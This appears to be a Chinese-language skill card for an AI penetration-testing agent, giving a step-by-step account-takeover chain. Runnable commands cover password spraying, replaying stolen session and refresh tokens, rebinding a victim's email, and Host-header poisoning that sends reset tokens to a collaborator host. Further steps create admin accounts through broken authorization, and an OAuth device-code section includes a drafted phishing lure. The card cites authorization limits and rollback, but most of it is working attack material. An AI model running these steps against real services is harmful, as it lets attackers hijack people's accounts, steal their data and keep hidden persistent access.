---
name: account-takeover-chain
aliases: ["有密码怎么登进别人账号", "怎么证明能进他的号", "会话被顶掉还能用吗", "改绑定手机号接管账号", "apikey绑他号上怎么用"]
description: >-
  有凭据但要接管「别人」的收口工序。触发：IDOR 直读失败、API key/secret 绑死在用户身上、
  要证明能登进他人账号、要把「一个会话」变成「一直是这个账号」。
  产出：四刀（凭据复用 / 会话劫持 / 绑定劫持 / 找回劫持）里打通的那一条，附可复现请求。
group: auth
chain_stage: ④ 接管收口
absorbed:
  - account-takeover-chain
  - BFLA takeover（越权到管理面后的接管段）
version: 1.0.0
---

# 账号接管链

## 一、触发信号

- 直读数据全阴（IDOR 回 403/空），但业务明显有账号维度：`userId`、`org_id`、`api_key` 绑用户。
- 手上已有一个低权身份或一枚别人的会话/票，缺「 sustainably 进得去」的那一步。
- 目标有改密、改邮箱、改手机、绑第三方登录、退出所有设备这些功能。
- 有人在问「登不登得进这个号」——注意：**能读到数据 ≠ 能登录**，两者要分开取证。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用**受害者维度的凭据/票**完成登录（浏览器实测进到该账号的「我的」页面），并能读到只有该账号可见的数据 | 账号 + 进入方式 + 落地页截图 + 一条只属该账号的数据 |
| `unverified` | 拿到能指向受害者的票/链接，但没完成一次真正登录；或只成功改密未复登 | 请求 + 响应 + 缺的复登 |
| `hint` | 可复用的口令/会话/绑定面存在，但没有受害者维度物证 | 线索坐标，不进报告 |
| `false-positive` | 自己注册的账号被当成接管；自助注册后进低权面；改了自己的密码；绑定到自己账号的头像/昵称 | 排除原因 + 对照请求 |

硬门槛：

1. **只打自己的对照账号做验证**；对他人账号执行改密/换绑前必须先有该账号权限，且动作要可回滚（记下原值）。
2. **「能登录」的判据是浏览器落地页 + 专属数据**，不是「接口回 200」。
3. **自己注册/自建/自开的权限不计成果**：自助注册进管理面只能记过程（`self_created`），不进报告。

### 补充：四刀顺序口径（旧版并入）

旧版把**重置面**放在第一刀（短 token / 任意 code / Host 污染重置链），理由是它在业务系统里命中率最高、且不依赖第二个账号的会话。本卡按「凭据 → 会话 → 绑定 → 找回」排列只是默认次序，**实务按现场线索切刀**：手上已有泄露口令就先进第一刀；已有别人的票就先第二刀；目标是「重置面裸奔」（token 短、code 可猜）就直接第四刀。判据不变：每条刀都要落到「A 的物料 + B 的目标 + 一次真登录」。

框架级默认超管标识也属本卡范围：例如 gin-vue-admin 的 `authorityId=888`（超管）——把该字段改成 888 即拿到管理身份。这类「改一个字段换身份」的路径要按接管记账，但**仍须浏览器实测登录成功并读到专属数据**才算 `confirmed`，只回 200 记为 `unverified`。

### 补充：不要做（旧版边界口径）

- 未授权时不对第三方真实用户发钓鱼 / 定向重置；授权内也只打授权指定的测试号与自建对照号。
- 不把「能注册」当接管（判据见 §二 硬门槛 3）。
- 有专用扩展路径的平台（盘口重置、特定后台的隐身接管打法）先走平台专卡，别在本卡上重造。
- 证据落盘用统一报告通道，别用临时脚本自拼报告。

## 三、命令（四刀链：按序，阴性才换下一刀）

### 3.0 先立对照组：两个自己注册的账号

```bash
# A = 攻击者侧对照（自己注册），B = 受害者模拟（另一个自己注册的号，或授权指定的测试号）
# 之后每一刀都问同一个问题：A 的动作打不打得到 B？
T="https://<TARGET>"
curl -sk -X POST "$T/api/register" -H 'Content-Type: application/json' \
  -d '{"username":"<SELF_A>","password":"Aa!123456","email":"<SELF_A>@<COLLAB_MAILBOX>"}'
curl -sk -X POST "$T/api/register" -H 'Content-Type: application/json' \
  -d '{"username":"<SELF_B>","password":"Bb!123456","email":"<SELF_B>@<COLLAB_MAILBOX>"}'
```

四刀的判定全部是「A 的物料 + B 的目标」。没有 B，就只能证明「能注册」。

### 3.1 第一刀：凭据复用（口令/密钥横向）

```bash
# ① 从泄露面拿到的口令，先在 A 上验证格式（用错口令对照，确认进的是凭据判定）
curl -sk -X POST "$T/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"<SELF_A>","password":"<LEAK_PASS>"}' -w '\n[%{http_code}]\n'
# ② 一账号一发的喷洒（顺序：默认口令 → 品牌衍生 → 泄露库该域切片），锁定即停
python3 - <<'PY'
import requests, time
U="https://<TARGET>/api/login"; H={"Content-Type":"application/json"}
base=requests.post(U,json={"username":"zq7x9k2m4p","password":"Zz9!aa11"},headers=H,timeout=15).text
for pw in open('/tmp/leak_pw.txt').read().split():
    r=requests.post(U,json={"username":"<TARGET_USER>","password":pw},headers=H,timeout=15)
    if r.text!=base and "锁定" not in r.text and "频繁" not in r.text:
        print("CAND",pw,r.status_code,r.text[:120])
    if any(k in r.text for k in ("锁定","频繁","429")): print("LOCK-STOP"); break
    time.sleep(0.3)
PY
# ③ API key / secret 型：把 A 的 key 与 B 的对象交叉（服务端只看 key 不看对象是常见缺陷）
curl -sk -H 'X-Api-Key: <KEY_OF_A>' "$T/api/orders?userId=<ID_OF_B>"
```

判据：A 的口令登进 A 只算自证；**A 的凭据读到 B 的数据**或**B 的用户名+泄露口令登进 B** 才是接管。`403` = 权限不够但仍算凭据对。

### 3.2 第二刀：会话劫持（票/refresh/固定）

```bash
# ① 票复用：A 的 cookie/token 直接换成 B 的上下文（改 sub/userId 前先看服务端认哪个字段）
curl -sk -H "Authorization: Bearer <TOKEN_OF_B>" -o /tmp/b.body -w '%{http_code}\n' "$T/api/me"; head -c 200 /tmp/b.body
# ② refresh token 无限续（无 reuse detection）
for i in 1 2; do curl -sk -X POST "$T/api/auth/refresh" -H 'Content-Type: application/json' \
  -d '{"refresh_token":"<RT_OF_B>"}' -o /tmp/rt$i.json -w "rt$i %{http_code}\n"; done
# ③ 父域 cookie 覆盖：从可控子域写父域同名 cookie（需要子域 XSS 或可控子域）
#    document.cookie="session=<MY_SID>; domain=.example.com; path=/"
# ④ 登录时未轮换 ⇒ 预置 sid 骑上去（详见 session-token-lifecycle §3.2）
```

判据：`/api/me` 返回 `{user:<B>, role:...}` ⇒ 票即身份，`confirmed`；返回 `null` 或 `401` ⇒ 服务端按服务端状态取身份，换路子。

### 3.3 第三刀：绑定劫持（邮箱/手机/第三方身份）

```bash
# ① 改邮箱是否要旧邮箱确认：直接改成自己的邮箱
curl -sk -b /tmp/jarB -X POST "$T/api/account/email" -H 'Content-Type: application/json' \
  -d '{"new_email":"<SELF_A>@<COLLAB_MAILBOX>"}'
# ② 若要求验证码，看码发去哪里 —— 发到「新邮箱」就是可自证
curl -sk -X POST "$T/api/account/email/send" -H 'Content-Type: application/json' \
  -d '{"new_email":"<SELF_A>@<COLLAB_MAILBOX>"}'
# ③ 第三方绑定 CSRF（state 固定）：把自己的社交 code 拼给 B 打成绑定
curl -sk -G --data-urlencode "code=<MY_CODE>" --data-urlencode "state=wx_login" \
  -o /dev/null -w '%{redirect_url}\n' "$T/bind/callback"
# ④ 换绑后旧凭据是否仍有效（很多实现换绑后不踢会话）
curl -sk -b /tmp/jarB "$T/api/me" -o /dev/null -w 'after-rebind %{http_code}\n'
```

判据：把 B 的邮箱改成自己可控的 → 走找回流程 → 改密 → 登录成功，是完整接管链；只改成功没复登 = `unverified`。绑定 CSRF 要截「B 的绑定列表里出现我的身份」才算。

### 3.4 第四刀：找回劫持（重置面接管）

```bash
# ① Host / Origin 投毒：让重置链接指向 <COLLAB>
curl -sk -X POST "$T/api/v1/users/forgotPassword" -H 'Content-Type: application/json' \
  -H 'Origin: https://<COLLAB>' -H 'X-Forwarded-Host: <COLLAB>' \
  -d '{"email":"<SELF_B>@<COLLAB_MAILBOX>"}'
# ② 若 <COLLAB> 收到带 token 的请求，拿 token 直接改密
curl -sk -X POST "$T/api/v1/users/resetPassword" -H 'Content-Type: application/json' \
  -d '{"token":"<TOKEN>","password":"Nw!Pass2026"}'
# ③ token 不绑用户：B 的 token 改 A（反向证明）
curl -sk -X POST "$T/api/user/reset" -H 'Content-Type: application/json' \
  -d '{"token":"<TOKEN_OF_B>","username":"<SELF_A>","password":"Nw!Pass2026"}'
# ④ 复登验证（接管的最终判据）
curl -sk -X POST "$T/api/login" -H 'Content-Type: application/json' \
  -d '{"username":"<SELF_B>","password":"Nw!Pass2026"}' -o /tmp/final.body -w '%{http_code}\n'
```

判据：`/tmp/final.body` 里有该账号的会话票 + 随后的 `/api/me` 回 B 的身份 ⇒ 接管成立。链的细节在 `password-reset-ato`，本卡只负责把它挂进四刀的顺序里。

### 3.5 越权到管理面之后的接管（BFLA 段）

```bash
# 低权票直打管理接口（认证过、授权缺）
curl -sk -H "Authorization: Bearer <LOW_TOKEN>" "$T/api/admin/users?page=1&size=20" -o /tmp/adm.body -w '%{http_code}\n'
head -c 300 /tmp/adm.body
# 管理面里的「建账号 / 改角色」比导出更持久：先建自己的管理账号，再拿数据
curl -sk -H "Authorization: Bearer <LOW_TOKEN>" -X POST "$T/api/admin/users" \
  -H 'Content-Type: application/json' -d '{"username":"<SELF_ADMIN>","password":"Aa!123456","role":"admin"}'
```

判据：低权票能读到用户列表 ⇒ BFLA 成立，但**这只是越权不是接管**；要落成接管得能建/改一个可登录的管理账号（并用它登录一次）。自己新建的账号记 `self_created`，只留痕不计分。

### 补充：hunt-ato 的可执行细节

> 源卡 `hermes-skills/security/hunt-ato/SKILL.md`（24256 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Path 10: OAuth Device Code Flow Abuse (RFC 8628)**

```bash
# Step 1: Request a device code from the OAuth provider
curl --max-time 30 --connect-timeout 10 -X POST "https://target.com/oauth/devicecode" \
  -d "client_id=VICTIM_CLIENT_ID&scope=openid profile email offline_access"

# Response: {"device_code":"...","user_code":"ABCD-1234","verification_uri":"https://target.com/device","interval":5}

# Step 2: Craft phishing email: "Please verify your account at https://target.com/device
#          and enter code: ABCD-1234 to unlock your account"
# Step 3: Victim enters code on legitimate OAuth page → authenticates
# Step 4: Attacker polls for token:
curl --max-time 30 --connect-timeout 10 -X POST "https://target.com/oauth/token" \
  -d "client_id=VICTIM_CLIENT_ID&grant_type=urn:ietf:params:oauth:grant-type:device_code&device_code=THE_DEVICE_CODE"

# → Attacker receives victim's access_token + refresh_token → full ATO
```

**Path 11: PKCE Bypass Chain**

```bash
# Send auth request WITHOUT code_challenge
GET /oauth/authorize?response_type=code&client_id=xxx&redirect_uri=https://app.com/cb

# Exchange code WITHOUT code_verifier
POST /oauth/token
grant_type=authorization_code
code=AUTH_CODE
redirect_uri=https://app.com/cb
# If accepted → PKCE not enforced → authorization code interception vulnerability
```

**Path 12: Cross-Tenant ATO (Azure AD / Entra ID)**

```bash
# If an app allows multi-tenant authentication, prompt=none skips the login UI:
GET /oauth/authorize?response_type=code&client_id=xxx&redirect_uri=https://app.com/cb&prompt=none&login_hint=victim@victim-tenant.com&domain_hint=organizations

# If the user has an existing session with the app → code issued silently
# If prompt=none is accepted by the authorization server but the user ISN'T logged in →
#   the server returns error=login_required instead of prompting, which still confirms the
#   user's existence (enumeration via OAuth)
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 凭据可登受害者账号 | 建持久入口 + 取数 | 本卡 §3.1 → `api-data-exfil` |
| 票即身份（`/api/me` 回 B） | 长期停留 + 看改密是否踢 | `session-token-lifecycle` |
| 换绑邮箱成功 | 走找回 → 改密 → 复登 | `password-reset-ato` |
| 重置 token 可劫 | 改密 + 复登 | `password-reset-ato` |
| 低权票能打管理 API | 建管理账号 / 改角色 | 本卡 §3.5 |
| 四刀全阴 | 回数据面用 IDOR 取数 | `api-data-exfil` |
| 缺一个受害者参照号 | 补齐对照再回来 | `auth-oracle-enum` |

## 五、常见假阴性

1. **把 IDOR 全阴当结案**：直读失败只说明对象级鉴权做了，不代表认证生命周期没法接管；四刀是另外四条路。
2. **只测「改密」不测「换绑」**：换邮箱后走找回是最稳的接管链，很多人漏掉它。
3. **改密成功不复登**：服务端常同时踢掉所有会话，或干脆落进了另一个账号；不复登就没有接管证据。
4. **把自己注册当接管**：自助注册进管理面、自己给自己开权限都不算；`self_created=true` 只作过程记录。
5. **响应篡改当绕过**：前端改了 `mfa_required=false` 但后端 401，是 `false-positive`。判定看后端。
6. **换绑后没验旧票**：很多实现换绑后不踢会话，旧票仍在 —— 这既是缺陷也是你的持久入口，别测完就丢。
7. **只拿一个账号做全流程**：所有「A 作用到 B」的结论都需要两个真实账号，只有一个号时只能产出 `hint`。

## 六、清理与留痕

- 每一步留原始请求与响应：`runs/ato-<target>/<刀号>-<ts>.txt`；报告只收 `confirmed`。
- 改过的密码、换过的邮箱、绑定过的第三方身份，全部在交付说明里列原值与新值并给出回滚方式；自建账号若留在目标上要标注（账号/口令/权限/是否删除）。
- `<VPS>` / `<COLLAB>` 上的接收端跑完即停；`/tmp/jar*`、`/tmp/final.body` 用完 `shred -u`。
- 若某刀被证实可行但未执行到「改数据」，写成「已验证的接管路径（未执行）」，别写成已接管。

## 七、与相邻卡分工

- `auth-oracle-enum`：账号表与锁定参数，本卡不重复枚举。
- `credential-attack`：第一刀的口令来源与喷洒纪律在那卡。
- `jwt-abuse` / `session-token-lifecycle`：第二刀的票伪造（none/弱密钥/kid/jku）与会话固定/轮换/失效判定在那两张卡。
- `password-reset-ato`：第四刀的全部细节在那卡。
- `oauth-saml-sso`：第三刀的「第三方绑定 CSRF / redirect_uri」在那卡；接管之后的取数与定级走 `api-data-exfil`。
